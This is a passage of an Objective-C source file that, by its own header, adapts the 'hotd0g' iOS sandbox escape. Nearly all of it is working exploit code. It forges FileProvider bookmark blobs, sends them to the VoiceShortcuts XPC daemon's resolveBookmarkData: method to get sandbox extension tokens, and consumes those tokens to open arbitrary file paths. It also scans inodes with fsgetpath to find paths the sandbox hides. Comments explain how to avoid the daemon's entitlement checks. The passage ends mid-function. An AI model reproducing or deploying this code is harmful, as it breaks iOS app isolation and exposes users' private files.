//
//  Hotd0gShim.m
//  AirBeep
//
//  Based on hotd0g by Simon Münch (lostfnm):
//  https://github.com/lostfnm/hotd0g
//

/*
     hotd0g - A sandbox escape for iOS 15.0 - 27.3 (RC).
     Copyright (C) 2026 Simon Münch (lostfnm)

     This program is free software: you can redistribute it and/or modify
     it under the terms of the GNU General Public License as published by
     the Free Software Foundation, either version 3 of the License, or
     (at your option) any later version.

     This program is distributed in the hope that it will be useful,
     but WITHOUT ANY WARRANTY; without even the implied warranty of
     MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
     GNU General Public License for more details.

     You should have received a copy of the GNU General Public License
     along with this program.  If not, see <https://www.gnu.org/licenses/>.
*/

#import "../include/Hotd0gShim.h"

#import <dirent.h>
#import <dlfcn.h>
#import <errno.h>
#import <fcntl.h>
#import <libkern/OSByteOrder.h>
#import <limits.h>
#import <stdarg.h>
#import <stdatomic.h>
#import <stdlib.h>
#import <string.h>
#import <sys/mount.h>
#import <sys/stat.h>
#import <sys/syscall.h>
#import <sys/sysctl.h>
#import <sys/utsname.h>
#import <unistd.h>

#ifndef SYS_fsgetpath
#define SYS_fsgetpath 557
#endif

extern int64_t sandbox_extension_consume(const char *token);
extern char *sandbox_extension_issue_file(const char *extension_class, const char *path, uint32_t flags);

// The vendored blobswap backend (Nugget/Core/Blobswap). Its grant is the
// default sandbox escape; hotd0g's own carrier stays as the fallback.
#import "Blobswap/blob_swap.h"

@class FPSandboxingURLWrapper;

/// `resolveBookmarkData:completion:` replies with THREE arguments
/// (wrapper, bookmark, error). Matching the exact signature matters — a bare
/// `(id)` reply yields a misleading 4097/INTERRUPTED error.
@protocol HDVoiceShortcuts <NSObject>
- (void)getVoiceShortcutsWithCompletion:(void (^)(NSArray *shortcuts, NSError *error))completion;
- (void)resolveBookmarkData:(NSData *)data
                 completion:(void (^)(FPSandboxingURLWrapper *wrapper, NSData *bookmark, NSError *error))completion;
@end

#pragma mark - logging

static void (^gLog)(NSString *) = nil;

void hd_set_logger(void (^log)(NSString *line)) { gLog = [log copy]; }

static void L(NSString *format, ...) {
    va_list args;
    va_start(args, format);
    NSString *line = [[NSString alloc] initWithFormat:format arguments:args];
    va_end(args);
    fprintf(stdout, "[hotd0g] %s\n", line.UTF8String ?: "(null)");
    fflush(stdout);
    NSLog(@"[hotd0g] %@", line);
    void (^log)(NSString *) = gLog;
    if (log) log(line);
}

static NSString *ErrnoDetail(int code) {
    return [NSString stringWithFormat:@"%s (errno %d)", strerror(code), code];
}

static NSString *NormalizedPrivatePath(NSString *path) {
    if (!path.length) return @"";
    return [path hasPrefix:@"/var/"] ? [@"/private" stringByAppendingString:path] : path;
}

#pragma mark - code signature

/// Reads the entitlements of the running process and the embedded provisioning
/// profile. A refused XPC lookup can then be told apart from a signature that
/// simply lacks `com.apple.developer.siri`, which no amount of retrying fixes.
NSDictionary *hd_signing_info(void) {
    NSMutableDictionary *info = [NSMutableDictionary dictionary];

    void *security = dlopen("/System/Library/Frameworks/Security.framework/Security", RTLD_NOW);
    CFTypeRef (*createFromSelf)(CFAllocatorRef) =
        security ? (CFTypeRef (*)(CFAllocatorRef))dlsym(security, "SecTaskCreateFromSelf") : NULL;
    CFTypeRef (*copyValue)(CFTypeRef, CFStringRef, CFTypeRef *) =
        security ? (CFTypeRef (*)(CFTypeRef, CFStringRef, CFTypeRef *))dlsym(security,
            "SecTaskCopyValueForEntitlement") : NULL;

    NSString *siri = @"unknown";
    NSString *team = @"";
    NSString *appID = @"";
    if (createFromSelf && copyValue) {
        CFTypeRef task = createFromSelf(kCFAllocatorDefault);
        if (task) {
            CFTypeRef siriValue = copyValue(task, CFSTR("com.apple.developer.siri"), NULL);
            if (!siriValue) {
                siri = @"absent";
            } else {
                BOOL enabled = YES;
                if ([(__bridge id)siriValue isKindOfClass:[NSNumber class]])
                    enabled = [(__bridge id)siriValue boolValue];
                siri = enabled ? @"present" : @"absent";
                CFRelease(siriValue);
            }

            CFTypeRef teamValue = copyValue(task, CFSTR("com.apple.developer.team-identifier"), NULL);
            if (teamValue) {
                if ([(__bridge id)teamValue isKindOfClass:[NSString class]])
                    team = [NSString stringWithString:(__bridge NSString *)teamValue];
                CFRelease(teamValue);
            }

            CFTypeRef appValue = copyValue(task, CFSTR("application-identifier"), NULL);
            if (appValue) {
                if ([(__bridge id)appValue isKindOfClass:[NSString class]])
                    appID = [NSString stringWithString:(__bridge NSString *)appValue];
                CFRelease(appValue);
            }
            CFRelease(task);
        }
    }

    // The embedded profile is a CMS blob whose plist payload is plain text, so a
    // byte search is enough to tell whether the profile carries the entitlement.
    NSString *profilePath = [[[NSBundle mainBundle] bundlePath]
        stringByAppendingPathComponent:@"embedded.mobileprovision"];
    NSData *profile = [NSData dataWithContentsOfFile:profilePath];
    BOOL profileHasSiri = NO;
    if (profile.length) {
        NSData *needle = [@"com.apple.developer.siri" dataUsingEncoding:NSUTF8StringEncoding];
        profileHasSiri = [profile rangeOfData:needle options:0
                                       range:NSMakeRange(0, profile.length)].location != NSNotFound;
    }

    // siriactionsd checks the client's application-identifier and refuses a
    // signature whose app id belongs to another app (NSCocoaErrorDomain 4097 on
    // the first message). Shared signing profiles are often bound to a different
    // bundle id, which looks exactly like a permission bug otherwise.
    NSString *bundleID = [[NSBundle mainBundle] bundleIdentifier] ?: @"";
    BOOL bundleMismatch = appID.length > 0 && bundleID.length > 0 &&
        ![appID hasSuffix:[@"." stringByAppendingString:bundleID]];

    info[@"siriEntitlement"] = siri;
    info[@"teamIdentifier"] = team;
    info[@"applicationIdentifier"] = appID;
    info[@"bundleMismatch"] = @(bundleMismatch);
    info[@"profilePresent"] = @(profile.length > 0);
    info[@"profileHasSiri"] = @(profileHasSiri);
    info[@"summary"] = [NSString stringWithFormat:@"siri=%@ team=%@ appid=%@ bundleMatch=%@ profile=%@ siriInProfile=%@",
        siri, team.length ? team : @"-", appID.length ? appID : @"-",
        bundleMismatch ? @"NO" : @"yes",
        profile.length ? @"yes" : @"no", profileHasSiri ? @"yes" : @"no"];
    return info;
}

#pragma mark - XPC connection state

static id gConn = nil;
static id<HDVoiceShortcuts> gProxy = nil;
static _Atomic(bool) gInterrupted = false;
static _Atomic(bool) gInvalidated = false;
static NSString *gLastXPCError = nil;
static dispatch_semaphore_t gPendingSemaphore = nil;

static NSLock *ConnectLock(void) {
    static NSLock *lock;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ lock = [NSLock new]; });
    return lock;
}

static NSLock *ErrorLock(void) {
    static NSLock *lock;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ lock = [NSLock new]; });
    return lock;
}

static void SetLastXPCError(NSString *error) {
    NSLock *lock = ErrorLock();
    [lock lock];
    gLastXPCError = [error copy];
    [lock unlock];
}

static NSString *LastXPCError(void) {
    NSLock *lock = ErrorLock();
    [lock lock];
    NSString *error = gLastXPCError;
    [lock unlock];
    return error;
}

/// The proxy's error handler fires when a call cannot be delivered. Wake the
/// waiting call immediately instead of letting it sit until the timeout.
static void BeginPending(dispatch_semaphore_t semaphore) {
    NSLock *lock = ErrorLock();
    [lock lock];
    gPendingSemaphore = semaphore;
    [lock unlock];
}

static void EndPending(void) {
    NSLock *lock = ErrorLock();
    [lock lock];
    gPendingSemaphore = nil;
    [lock unlock];
}

static void SignalPending(void) {
    NSLock *lock = ErrorLock();
    [lock lock];
    dispatch_semaphore_t semaphore = gPendingSemaphore;
    gPendingSemaphore = nil;
    [lock unlock];
    if (semaphore) dispatch_semaphore_signal(semaphore);
}

static BOOL ConnectionLost(void) {
    return atomic_load(&gInterrupted) || atomic_load(&gInvalidated);
}

static void ResetConnectionLocked(void) {
    if (gConn) {
        [gConn setInterruptionHandler:nil];
        [gConn setInvalidationHandler:nil];
        [gConn invalidate];
    }
    gConn = nil;
    gProxy = nil;
    atomic_store(&gInterrupted, false);
    atomic_store(&gInvalidated, false);
}

static void LoadFrameworks(void) {
    const char *paths[] = {
        "/System/Library/PrivateFrameworks/VoiceShortcuts.framework/VoiceShortcuts",
        "/System/Library/PrivateFrameworks/LinkServices.framework/LinkServices",
        "/System/Library/PrivateFrameworks/LinkMetadata.framework/LinkMetadata",
        "/System/Library/PrivateFrameworks/WorkflowKit.framework/WorkflowKit",
        "/System/Library/Frameworks/FileProvider.framework/FileProvider",
    };
    for (int i = 0; i < 5; i++) {
        void *handle = dlopen(paths[i], RTLD_NOW);
        const char *name = strrchr(paths[i], '/') + 1;
        if (handle) {
            L(@"dlopen %s -> ok", name);
        } else {
            const char *error = dlerror();
            L(@"dlopen %s -> %s", name, error ? error : "failed");
        }
    }
}

NSDictionary *hd_connect(void) {
    NSLock *lock = ConnectLock();
    [lock lock];

    // A connection that was interrupted or invalidated cannot be reused.
    if (ConnectionLost()) {
        ResetConnectionLocked();
    }
    if (gProxy && gConn) {
        [lock unlock];
        return @{ @"ok": @YES, @"stage": @"done", @"detail": @"reused the live connection" };
    }

    LoadFrameworks();

    NSDictionary *signing = hd_signing_info();
    L(@"signing: %@", signing[@"summary"]);

    Class connectionClass = NSClassFromString(@"NSXPCConnection");
    if (!connectionClass) {
        [lock unlock];
        return @{ @"ok": @NO, @"stage": @"connect", @"detail": @"NSXPCConnection is unavailable" };
    }

    id connection = nil;
#pragma clang diagnostic push
#pragma clang diagnostic ignored "-Warc-performSelector-leaks"
    connection = [[connectionClass alloc] performSelector:NSSelectorFromString(@"initWithMachServiceName:options:")
                                              withObject:@"com.apple.siri.VoiceShortcuts.xpc"
                                              withObject:nil];
#pragma clang diagnostic pop
    if (!connection) {
        [lock unlock];
        return @{ @"ok": @NO, @"stage": @"connect", @"detail": @"could not create the XPC connection" };
    }
    gConn = connection;

    // Build the interface from the daemon's real protocol so the wire signature
    // cannot be ours to get wrong; fall back to the local declaration only when
    // the framework did not load.
    Protocol *realProtocol = NSProtocolFromString(@"VCVoiceShortcutManagerXPCInterface");
    NSXPCInterface *interface = realProtocol
        ? [NSXPCInterface interfaceWithProtocol:realProtocol]
        : [NSXPCInterface interfaceWithProtocol:@protocol(HDVoiceShortcuts)];
    L(realProtocol ? @"interface: real VCVoiceShortcutManagerXPCInterface"
                   : @"WARNING: real protocol absent, using the local declaration");

    [gConn setRemoteObjectInterface:interface];
    [gConn setInterruptionHandler:^{
        atomic_store(&gInterrupted, true);
        L(@"!! XPC connection interrupted");
    }];
    [gConn setInvalidationHandler:^{
        atomic_store(&gInvalidated, true);
        L(@"!! XPC connection invalidated");
    }];
    [gConn resume];

    SetLastXPCError(nil);
    gProxy = [gConn remoteObjectProxyWithErrorHandler:^(NSError *error) {
        NSString *detail = [NSString stringWithFormat:@"%@ %ld %@", error.domain,
                            (long)error.code, error.localizedDescription ?: @""];
        SetLastXPCError(detail);
        L(@"XPC proxy error: %@", detail);
        // The message could not be delivered, so the connection is no longer
        // trustworthy: make the next call reconnect instead of reusing it.
        atomic_store(&gInvalidated, true);
        SignalPending();
    }];

    // The daemon's control call (`getVoiceShortcutsWithCompletion:`) is gated by
    // `com.apple.developer.siri` AND by Apple's own signing. A sideloaded build
    // that merely carries the entitlement still gets 4097 and the connection is
    // interrupted (siri=present in the session log, still interrupted), which
    // then breaks `resolveBookmarkData:` — the ungated method WCLab relies on.
    // So never make the control call; let the first real resolve decide whether
    // the connection works.
    [lock unlock];
    L(@"connect: ready (skipped the gated control call)");
    return @{ @"ok": @YES, @"stage": @"done", @"detail": @"connected" };
}

#pragma mark - bookmark blob structure

static uint32_t BMRead32(NSData *data, NSUInteger offset, BOOL *ok) {
    if (offset + 4 > data.length) { *ok = NO; return 0; }
    uint32_t value = 0;
    [data getBytes:&value range:NSMakeRange(offset, 4)];
    return OSSwapLittleToHostInt32(value);
}

/// Record offset for a TOC key, or UINT32_MAX. Walks the whole TOC chain.
static uint32_t BMKeyOffset(NSData *data, NSUInteger header, uint32_t key) {
    BOOL ok = YES;
    uint32_t tocOffset = BMRead32(data, header, &ok);
    int guard = 0;
    while (tocOffset && ok && guard++ < 8) {
        NSUInteger table = header + tocOffset;
        uint32_t next = BMRead32(data, table + 12, &ok);
        uint32_t count = BMRead32(data, table + 16, &ok);
        if (!ok || count > 256) break;
        for (uint32_t i = 0; i < count; i++) {
            NSUInteger entry = table + 20 + i * 12;
            uint32_t entryKey = BMRead32(data, entry, &ok);
            uint32_t entryOffset = BMRead32(data, entry + 4, &ok);
            if (!ok) break;
            if (entryKey == key) return entryOffset;
        }
        tocOffset = next;
    }
    return UINT32_MAX;
}

/// Appends one record and returns its new offset (relative to the header).
static uint32_t BMAppend(NSMutableData *body, uint32_t type, const void *bytes, uint32_t length) {
    while (body.length % 4) {
        uint8_t zero = 0;
        [body appendBytes:&zero length:1];
    }
    uint32_t offset = (uint32_t)body.length;
    uint32_t lengthLE = OSSwapHostToLittleInt32(length);
    uint32_t typeLE = OSSwapHostToLittleInt32(type);
    [body appendBytes:&lengthLE length:4];
    [body appendBytes:&typeLE length:4];
    if (length) [body appendBytes:bytes length:length];
    while (body.length % 4) {
        uint8_t zero = 0;
        [body appendBytes:&zero length:1];
    }
    return offset;
}

/// Re-serializes a bookmark, preserving its header and TOC chain. Array records
/// (0x0601) hold child offsets, so children are emitted first and the offsets
/// rewritten.
static uint32_t BMEmit(NSData *source, NSUInteger header, uint32_t oldOffset,
                       NSMutableData *body, NSMutableDictionary *memo,
                       uint32_t leafOldOffset, NSData *leafReplacement,
                       uint32_t leafType, BOOL *bad) {
    if (*bad) return 0;
    // The leaf is emitted fresh, at its new length, and must not be memoised
    // against the old offset in case the same string record is shared.
    if (oldOffset == leafOldOffset && leafReplacement) {
        return BMAppend(body, leafType, leafReplacement.bytes, (uint32_t)leafReplacement.length);
    }
    NSNumber *seen = memo[@(oldOffset)];
    if (seen) return seen.unsignedIntValue;

    BOOL ok = YES;
    NSUInteger base = header + oldOffset;
    uint32_t length = BMRead32(source, base, &ok);
    uint32_t type = BMRead32(source, base + 4, &ok);
    if (!ok || base + 8 + length > source.length) { *bad = YES; return 0; }

    uint32_t newOffset;
    if (type == 0x0601) {
        NSMutableArray *children = [NSMutableArray array];
        for (uint32_t i = 0; i + 4 <= length; i += 4) {
            uint32_t child = BMRead32(source, base + 8 + i, &ok);
            if (!ok) { *bad = YES; return 0; }
            [children addObject:@(BMEmit(source, header, child, body, memo,
                                         leafOldOffset, leafReplacement, leafType, bad))];
            if (*bad) return 0;
        }
        NSMutableData *offsets = [NSMutableData data];
        for (NSNumber *number in children) {
            uint32_t value = OSSwapHostToLittleInt32(number.unsignedIntValue);
            [offsets appendBytes:&value length:4];
        }
        newOffset = BMAppend(body, 0x0601, offsets.bytes, (uint32_t)offsets.length);
    } else {
        newOffset = BMAppend(body, type, (const uint8_t *)source.bytes + base + 8, length);
    }
    memo[@(oldOffset)] = @(newOffset);
    return newOffset;
}

/// Raw bytes of the record a TOC key points at, with its type. Nil when the key
/// is absent.
static NSData *BMRecordFor(NSData *bookmark, uint32_t key, uint32_t *outType) {
    BOOL ok = YES;
    uint32_t header = BMRead32(bookmark, 12, &ok);
    if (!ok) return nil;
    uint32_t offset = BMKeyOffset(bookmark, header, key);
    if (offset == UINT32_MAX) return nil;
    NSUInteger base = header + offset;
    uint32_t length = BMRead32(bookmark, base, &ok);
    uint32_t type = BMRead32(bookmark, base + 4, &ok);
    if (!ok || base + 8 + length > bookmark.length) return nil;
    if (outType) *outType = type;
    return [bookmark subdataWithRange:NSMakeRange(base + 8, length)];
}

/// Full rebuild replacing ONE TOC key's record wholesale (any length/type).
static NSData *RebuildWithKey(NSData *source, uint32_t key, NSData *newRecord,
                              uint32_t newType, BOOL drop, NSString **error) {
    BOOL ok = YES;
    uint32_t header = BMRead32(source, 12, &ok);
    if (!ok || header < 16 || header > source.length) {
        if (error) *error = @"bad bookmark header";
        return nil;
    }
    uint32_t targetOffset = BMKeyOffset(source, header, key);
    if (targetOffset == UINT32_MAX && drop) {
        if (error) *error = [NSString stringWithFormat:@"key 0x%04x is absent", key];
        return nil;
    }

    NSMutableArray *tocIDs = [NSMutableArray array];
    NSMutableArray *tocEntries = [NSMutableArray array];
    uint32_t tocOffset = BMRead32(source, header, &ok);
    int guard = 0;
    while (tocOffset && ok && guard++ < 8) {
        NSUInteger table = header + tocOffset;
        uint32_t tableID = BMRead32(source, table + 8, &ok);
        uint32_t next = BMRead32(source, table + 12, &ok);
        uint32_t count = BMRead32(source, table + 16, &ok);
        if (!ok || count > 256) {
            if (error) *error = @"bad TOC";
            return nil;
        }
        NSMutableArray *entries = [NSMutableArray array];
        for (uint32_t i = 0; i < count; i++) {
            NSUInteger entry = table + 20 + i * 12;
            uint32_t entryKey = BMRead32(source, entry, &ok);
            uint32_t entryOffset = BMRead32(source, entry + 4, &ok);
            if (!ok) {
                if (error) *error = @"bad TOC entry";
                return nil;
            }
            if (drop && entryKey == key) continue;
            [entries addObject:@[@(entryKey), @(entryOffset)]];
        }
        [tocIDs addObject:@(tableID)];
        [tocEntries addObject:entries];
        tocOffset = next;
    }
    if (!tocIDs.count) {
        if (error) *error = @"no TOC";
        return nil;
    }
    if (targetOffset == UINT32_MAX && newRecord) {
        NSMutableArray *primary = tocEntries[0];
        if (primary.count >= 256) {
            if (error) *error = @"primary TOC is full";
            return nil;
        }
        [primary addObject:@[@(key), @(UINT32_MAX)]];
    }

    NSMutableData *body = [NSMutableData data];
    uint32_t zero = 0;
    [body appendBytes:&zero length:4];
    NSMutableDictionary *memo = [NSMutableDictionary dictionary];
    BOOL bad = NO;
    NSMutableArray *newEntries = [NSMutableArray array];
    for (NSArray *entries in tocEntries) {
        NSMutableArray *rewritten = [NSMutableArray array];
        for (NSArray *pair in entries) {
            uint32_t entryKey = [pair[0] unsignedIntValue];
            uint32_t entryOffset = [pair[1] unsignedIntValue];
            uint32_t newOffset = BMEmit(source, header, entryOffset, body, memo,
                                        newRecord ? targetOffset : UINT32_MAX,
                                        newRecord, newType, &bad);
            if (bad) {
                if (error) *error = @"record walk failed";
                return nil;
            }
            [rewritten addObject:@[@(entryKey), @(newOffset)]];
        }
        [newEntries addObject:rewritten];
    }

    NSMutableArray *tocOffsets = [NSMutableArray array];
    for (NSUInteger i = 0; i < newEntries.count; i++) {
        while (body.length % 4) {
            uint8_t pad = 0;
            [body appendBytes:&pad length:1];
        }
        [tocOffsets addObject:@(body.length)];
        NSArray *entries = newEntries[i];
        uint32_t count = (uint32_t)entries.count;
        uint32_t size = 20 + count * 12 - 8;
        uint32_t magic = 0xfffffffe;
        uint32_t tableID = [tocIDs[i] unsignedIntValue];
        uint32_t next = 0;
        uint32_t value;
        value = OSSwapHostToLittleInt32(size);   [body appendBytes:&value length:4];
        value = OSSwapHostToLittleInt32(magic);  [body appendBytes:&value length:4];
        value = OSSwapHostToLittleInt32(tableID);[body appendBytes:&value length:4];
        value = OSSwapHostToLittleInt32(next);   [body appendBytes:&value length:4];
        value = OSSwapHostToLittleInt32(count);  [body appendBytes:&value length:4];
        for (NSArray *pair in entries) {
            value = OSSwapHostToLittleInt32([pair[0] unsignedIntValue]);
            [body appendBytes:&value length:4];
            value = OSSwapHostToLittleInt32([pair[1] unsignedIntValue]);
            [body appendBytes:&value length:4];
            value = 0;
            [body appendBytes:&value length:4];
        }
    }
    for (NSUInteger i = 0; i + 1 < tocOffsets.count; i++) {
        uint32_t nextOffset = OSSwapHostToLittleInt32([tocOffsets[i + 1] unsignedIntValue]);
        [body replaceBytesInRange:NSMakeRange([tocOffsets[i] unsignedIntValue] + 12, 4)
                        withBytes:&nextOffset length:4];
    }
    uint32_t firstTOC = OSSwapHostToLittleInt32([tocOffsets[0] unsignedIntValue]);
    [body replaceBytesInRange:NSMakeRange(0, 4) withBytes:&firstTOC length:4];

    NSMutableData *output = [NSMutableData dataWithBytes:source.bytes length:header];
    [output appendData:body];
    uint32_t total = OSSwapHostToLittleInt32((uint32_t)output.length);
    [output replaceBytesInRange:NSMakeRange(4, 4) withBytes:&total length:4];
    return output;
}

static NSString *FPIDMake(NSString *blob, NSString *provider, NSString *domain, NSString *item) {
    return [NSString stringWithFormat:@"fp:/%@/%@/%@/%@", blob, provider, domain, item];
}

/// Reads the issued extension class straight out of the token. read-write is
/// checked FIRST because "read" is a prefix of "read-write".
static NSString *TokenClass(NSData *token) {
    if (!token.length) return @"none";
    NSString *text = [[NSString alloc] initWithData:token encoding:NSASCIIStringEncoding];
    if (!text) return @"binary";
    if ([text containsString:@"com.apple.app-sandbox.read-write"]) return @"read-write";
    if ([text containsString:@"com.apple.app-sandbox.read"])       return @"read";
    if ([text containsString:@"com.apple.security.exception"])      return @"exception";
    return @"unknown";
}

#pragma mark - bookmark resolution

static BOOL ResolveOnceTimeoutOnProxy(id proxy, NSData *bookmark,
                                      NSString **outURL, NSData **outScope,
                                      NSString **outError, NSTimeInterval timeout) {
    if (!proxy) {
        if (outError) *outError = @"no XPC proxy";
        return NO;
    }
    __block NSString *url = nil;
    __block NSString *error = nil;
    __block NSData *scope = nil;
    dispatch_semaphore_t semaphore = dispatch_semaphore_create(0);
    SetLastXPCError(nil);
    BeginPending(semaphore);
    [(id<HDVoiceShortcuts>)proxy resolveBookmarkData:bookmark
                                         completion:^(FPSandboxingURLWrapper *wrapper,
                                                      NSData *replyBookmark, NSError *replyError) {
        id object = (id)wrapper;
        if (object) {
            @try {
                scope = [object valueForKey:@"scope"];
                url = [[object valueForKey:@"url"] path];
            } @catch (NSException *exception) {
                error = exception.reason;
            }
        }
        if (replyError) {
            error = [NSString stringWithFormat:@"%@ %ld %@", replyError.domain,
                     (long)replyError.code, replyError.localizedDescription ?: @""];
        }
        dispatch_semaphore_signal(semaphore);
    }];
    BOOL timedOut = dispatch_semaphore_wait(semaphore,
        dispatch_time(DISPATCH_TIME_NOW, (int64_t)(timeout * NSEC_PER_SEC))) != 0;
    EndPending();
    if (timedOut) {
        if (outError) *outError = [NSString stringWithFormat:@"no reply within %.1f seconds", timeout];
        return NO;
    }
    NSString *proxyError = LastXPCError();
    if (!scope.length && !error.length && proxyError.length) {
        error = proxyError;
    }
    if (outURL) *outURL = url;
    if (outScope) *outScope = scope;
    if (outError) *outError = error;
    return scope.length > 0;
}

static BOOL ResolveOnceTimeout(NSData *bookmark, NSString **outURL, NSData **outScope,
                               NSString **outError, NSTimeInterval timeout) {
    return ResolveOnceTimeoutOnProxy(gProxy, bookmark, outURL, outScope, outError, timeout);
}

static int64_t ConsumeScope(NSData *scope) {
    if (!scope.length) return -1;
    NSMutableData *token = [scope mutableCopy];
    char nul = 0;
    [token appendBytes:&nul length:1];
    return sandbox_extension_consume((const char *)token.bytes);
}

static NSData *BookmarkFor(NSString *path, NSString **outError) {
    NSError *error = nil;
    NSData *bookmark = [[NSURL fileURLWithPath:path]
        bookmarkDataWithOptions:0
        includingResourceValuesForKeys:nil
        relativeToURL:nil
        error:&error];
    if (!bookmark.length && outError) {
        *outError = [NSString stringWithFormat:@"%@ %ld", error.domain, (long)error.code];
    }
    return bookmark;
}

#pragma mark - granting

static NSDictionary *hd_bookmark_grant(NSString *path);

/// blobswap carrier state. The bookmark itself lives in blobswap's backend
/// (bs_set_carrier); this flag only says whether one has been configured.
static _Atomic(bool) gBlobswapCarrier = false;

void hd_set_carrier(NSData *bookmark) {
    bs_set_carrier(bookmark);
    atomic_store(&gBlobswapCarrier, bookmark.length > 0);
}

BOOL hd_carrier_configured(void) {
    return atomic_load(&gBlobswapCarrier);
}

/// The blobswap backend's grant: it forges a FileProvider bookmark from the
/// user's On My iPhone carrier and consumes the resulting scope. Returns NO
/// when no carrier is configured or the target is outside the paths it
/// resolves (Media, Containers, Library), so the hotd0g path can take over.
static BOOL BlobswapGrant(NSString *canonical) {
    if (!atomic_load(&gBlobswapCarrier)) return NO;
    const char *target = canonical.fileSystemRepresentation;
    if (!target) return NO;
    bool granted = bs_grant(target);
    L(@"grant(%@): blobswap %@", canonical, granted ? @"ok" : @"failed");
    return granted ? YES : NO;
}

/// A carrier bookmark plus the two identifier components we must reuse: the
/// prefix (ignored by the daemon but structurally required) and a real domain.
static BOOL FPCarrier(NSData **outBookmark, NSString **outBlob, NSString **outDomain) {
    static NSData *carrier = nil;
    static NSString *blob = nil;
    static NSString *domain = nil;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        NSString *cloudDocs = @"/private/var/mobile/Library/Mobile Documents/com~apple~CloudDocs";
        NSString *error = nil;
        NSData *bookmark = BookmarkFor(cloudDocs, &error);
        if (!bookmark.length) {
            // Some builds hide the iCloud path until the process holds an
            // extension for the parent folder.
            L(@"carrier: bookmark failed (%@), granting the parent first", error ?: @"unknown");
            hd_bookmark_grant(@"/private/var/mobile/Library/Mobile Documents");
            bookmark = BookmarkFor(cloudDocs, &error);
        }
        NSData *record = BMRecordFor(bookmark, 0x2070, NULL);
        NSString *fpid = record ? [[NSString alloc] initWithData:record encoding:NSUTF8StringEncoding] : nil;
        NSArray *parts = [fpid componentsSeparatedByString:@"/"];
        if (parts.count >= 4) {
            carrier = bookmark;
            blob = parts[1];
            domain = parts[3];
            L(@"carrier: ready (%lu bytes, blob %lu chars)",
              (unsigned long)bookmark.length, (unsigned long)blob.length);
        } else {
            // No iCloud Drive on this device: the app's own container works as the
            // carrier and the daemon never validates the blob (hotd0g README), so a
            // synthetic one is enough. Mirrors the poc's PrepareCarrier fallback.
            NSError *ownError = nil;
            NSData *own = [[NSURL fileURLWithPath:NSHomeDirectory()]
                bookmarkDataWithOptions:0
                includingResourceValuesForKeys:nil
                relativeToURL:nil
                error:&ownError];
            if (own.length) {
                carrier = own;
                blob = @"AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA=";
                domain = @"";
                L(@"carrier: own container bookmark (%lu bytes, synthetic blob)",
                  (unsigned long)own.length);
            } else {
                L(@"carrier: no usable file-provider identifier (%@)", error ?: @"missing key 0x2070");
            }
        }
    });
    if (!carrier) return NO;
    if (outBookmark) *outBookmark = carrier;
    if (outBlob) *outBlob = blob;
    if (outDomain) *outDomain = domain;
    return YES;
}

static NSDictionary *ProbeProviderDomain(NSString *provider, NSString *domainOverride,
                                         NSString *item, NSTimeInterval timeout) {
    NSData *carrier = nil;
    NSString *blob = nil;
    NSString *domain = nil;
    if (!FPCarrier(&carrier, &blob, &domain)) {
        return @{ @"ok": @NO, @"stage": @"carrier",
                  @"detail": @"could not build the carrier bookmark" };
    }
    if (domainOverride != nil) domain = domainOverride;

    NSString *fpid = FPIDMake(blob, provider, domain, item);
    NSString *forgeError = nil;
    NSData *forged = RebuildWithKey(carrier, 0x2070,
                                    [fpid dataUsingEncoding:NSUTF8StringEncoding],
                                    0x0101, NO, &forgeError);
    if (!forged) {
        return @{ @"ok": @NO, @"stage": @"forge",
                  @"detail": forgeError ?: @"could not forge the bookmark" };
    }

    NSString *url = nil;
    NSString *error = nil;
    NSData *scope = nil;
    if (!ResolveOnceTimeout(forged, &url, &scope, &error, timeout)) {
        if (ConnectionLost()) {
            return @{ @"ok": @NO, @"stage": @"interrupted",
                      @"detail": @"the XPC connection was interrupted" };
        }
        NSString *detail = error.length ? error : @"no scope token in the reply";
        return @{ @"ok": @NO, @"stage": @"resolve", @"detail": detail };
    }

    int64_t handle = ConsumeScope(scope);
    if (handle < 0) {
        return @{ @"ok": @NO, @"stage": @"consume",
                  @"detail": @"the sandbox extension could not be consumed" };
    }
    NSString *resolved = NormalizedPrivatePath(url);
    L(@"grant(%@ %@): %@ (handle %lld, token %@)",
      provider, item, resolved.length ? resolved : @"?", handle, TokenClass(scope));
    return @{ @"ok": @YES, @"stage": @"done",
              @"path": resolved.length ? resolved : @"",
              @"handle": @(handle),
              @"tokenClass": TokenClass(scope) };
}

/// Grant one inode through the LocalStorage `fid=` namespace.
static NSDictionary *GrantFid(unsigned long long inode) {
    return ProbeProviderDomain(@"com.apple.FileProvider.LocalStorage", @"",
                               [NSString stringWithFormat:@"fid=%llu", inode], 8);
}

static NSString *PathForInode(unsigned long long inode, fsid_t fsid) {
    char buffer[PATH_MAX];
    long length = syscall(SYS_fsgetpath, buffer, sizeof(buffer), &fsid, inode);
    if (length <= 0 || length >= (long)sizeof(buffer)) return nil;
    buffer[length] = 0;
    return [NSString stringWithUTF8String:buffer];
}

/// fsgetpath names paths the sandbox hides, so a bounded scan of the data
/// volume's low inodes reveals the target directory and its ancestors without
/// needing access first. The scan is cached because it costs one syscall per
/// inode; the boot probe in `ResolveInodeByWalk` covers inodes above the bound.
static NSDictionary<NSString *, NSNumber *> *BuildInoMap(void) {
    static NSDictionary *map = nil;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        NSMutableDictionary *built = [NSMutableDictionary dictionary];
        struct statfs filesystem;
        if (statfs("/private/var/mobile", &filesystem) == 0) {
            fsid_t fsid = filesystem.f_fsid;
            for (unsigned long long inode = 1; inode <= 65536; inode++) {
                NSString *path = PathForInode(inode, fsid);
                if (!path) continue;
                built[NormalizedPrivatePath(path)] = @(inode);
            }
        }
        map = [built copy];
        L(@"inode map: %lu paths", (unsigned long)map.count);
    });
    return map;
}

/// Walks from a scanned (or bootstrapped) ancestor down to the leaf, using a
/// LocalStorage grant for each directory so its entries can be read.
static unsigned long long ResolveInodeByWalk(NSString *path) {
    NSDictionary<NSString *, NSNumber *> *map = BuildInoMap();
    NSNumber *known = map[path];
    if (known) return known.unsignedLongLongValue;

    NSArray<NSString *> *components = path.pathComponents;
    NSString *anchor = nil;
    unsigned long long anchorInode = 0;
    NSUInteger anchorIndex = 0;

    // Deepest ancestor the scan already named.
    for (NSInteger i = (NSInteger)components.count - 1; i >= 1; i--) {
        NSString *candidate = [NSString pathWithComponents:
                               [components subarrayWithRange:NSMakeRange(0, (NSUInteger)i)]];
        NSNumber *number = map[candidate];
        if (number) {
            anchor = candidate;
